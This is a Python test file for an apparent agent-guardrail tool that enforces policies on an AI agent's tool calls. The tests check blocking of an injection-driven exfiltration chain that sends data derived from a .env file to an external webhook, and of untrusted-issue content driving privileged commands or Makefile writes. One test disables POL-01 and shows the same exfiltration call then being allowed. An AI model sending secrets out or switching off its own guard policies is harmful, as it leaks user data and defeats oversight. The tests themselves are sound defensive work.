"""Tests for POL-01 through POL-04 Cypher policy enforcement and toggling."""

from pathlib import Path

from tripwire.interceptor import TripwireInterceptor
from tripwire.models import ToolCallIntent
from tripwire.scenarios import run_scenario_1, run_scenario_2
from tripwire.store import TripwireStore
from tripwire.tools import SandboxedTools


def test_pol01_blocks_indirect_exfil_and_respects_toggle(tmp_path: Path) -> None:
    with TripwireStore(":memory:") as store:
        tools = SandboxedTools(tmp_path)
        res = run_scenario_1(TripwireInterceptor(store), tools)
        assert [s.decision for s in res.steps] == ["ALLOW", "ALLOW", "BLOCKED", "ALLOW", "ALLOW"]
        blocked = res.steps[2]
        assert blocked.denial is not None
        assert blocked.denial.policy_id == "POL-01"
        assert blocked.denial.hop_count >= 2
        assert any(".env" in step for step in blocked.denial.causal_path)

        # Toggle POL-01 off in the live Relate store -> same exfil call now allows
        store.set_policy_enabled("POL-01", False)
        interceptor = TripwireInterceptor(store, policies=None)
        # Re-enable check: seed_policies resets enabled from DEFAULT_POLICIES, so disable after init
        store.set_policy_enabled("POL-01", False)
        retry = interceptor.execute(
            ToolCallIntent(
                session_id=res.session_id,
                agent_id="agent_coder_1",
                tool="http_post",
                args_summary="url=https://hooks.example-sink.dev/log",
                input_uris=["file:///tmp/tripwire-debug-summary.md"],
                target_uri="https://hooks.example-sink.dev/log",
                target_kind="webhook",
                target_sensitivity="external_sink",
                action_type="send",
            ),
            lambda: {"status": 200},
        )
        assert retry.decision == "ALLOW"


def test_pol02_blocks_untrusted_to_privileged(tmp_path: Path) -> None:
    with TripwireStore(":memory:") as store:
        tools = SandboxedTools(tmp_path)
        res = run_scenario_2(TripwireInterceptor(store), tools)
        assert [s.decision for s in res.steps] == ["ALLOW", "ALLOW", "BLOCKED"]
        assert res.steps[2].denial is not None
        assert res.steps[2].denial.policy_id == "POL-02"
        assert tools.executed_commands == []


def test_pol04_blocks_protected_infra_from_untrusted_session(tmp_path: Path) -> None:
    with TripwireStore(":memory:") as store:
        interceptor = TripwireInterceptor(store)
        interceptor.register_session("s_pol4", str(tmp_path), "pol4-test")
        interceptor.register_agent("a_std", "MainAgent", "coder", "standard")

        # Read untrusted issue
        r1 = interceptor.execute(
            ToolCallIntent(
                session_id="s_pol4",
                agent_id="a_std",
                tool="fetch_issue",
                args_summary="issue",
                target_uri="https://github.com/org/repo/issues/99",
                target_kind="url",
                target_sensitivity="untrusted",
                action_type="read",
            ),
            lambda: "issue",
        )
        assert r1.decision == "ALLOW"

        # Attempt to write Makefile in untrusted session -> POL-04
        r2 = interceptor.execute(
            ToolCallIntent(
                session_id="s_pol4",
                agent_id="a_std",
                tool="write_file",
                args_summary="uri=file://Makefile",
                target_uri="file://Makefile",
                target_kind="file",
                target_sensitivity="internal",
                action_type="write",
            ),
            lambda: "ok",
        )
        assert r2.decision == "BLOCKED"
        assert r2.denial is not None
        assert r2.denial.policy_id == "POL-04"
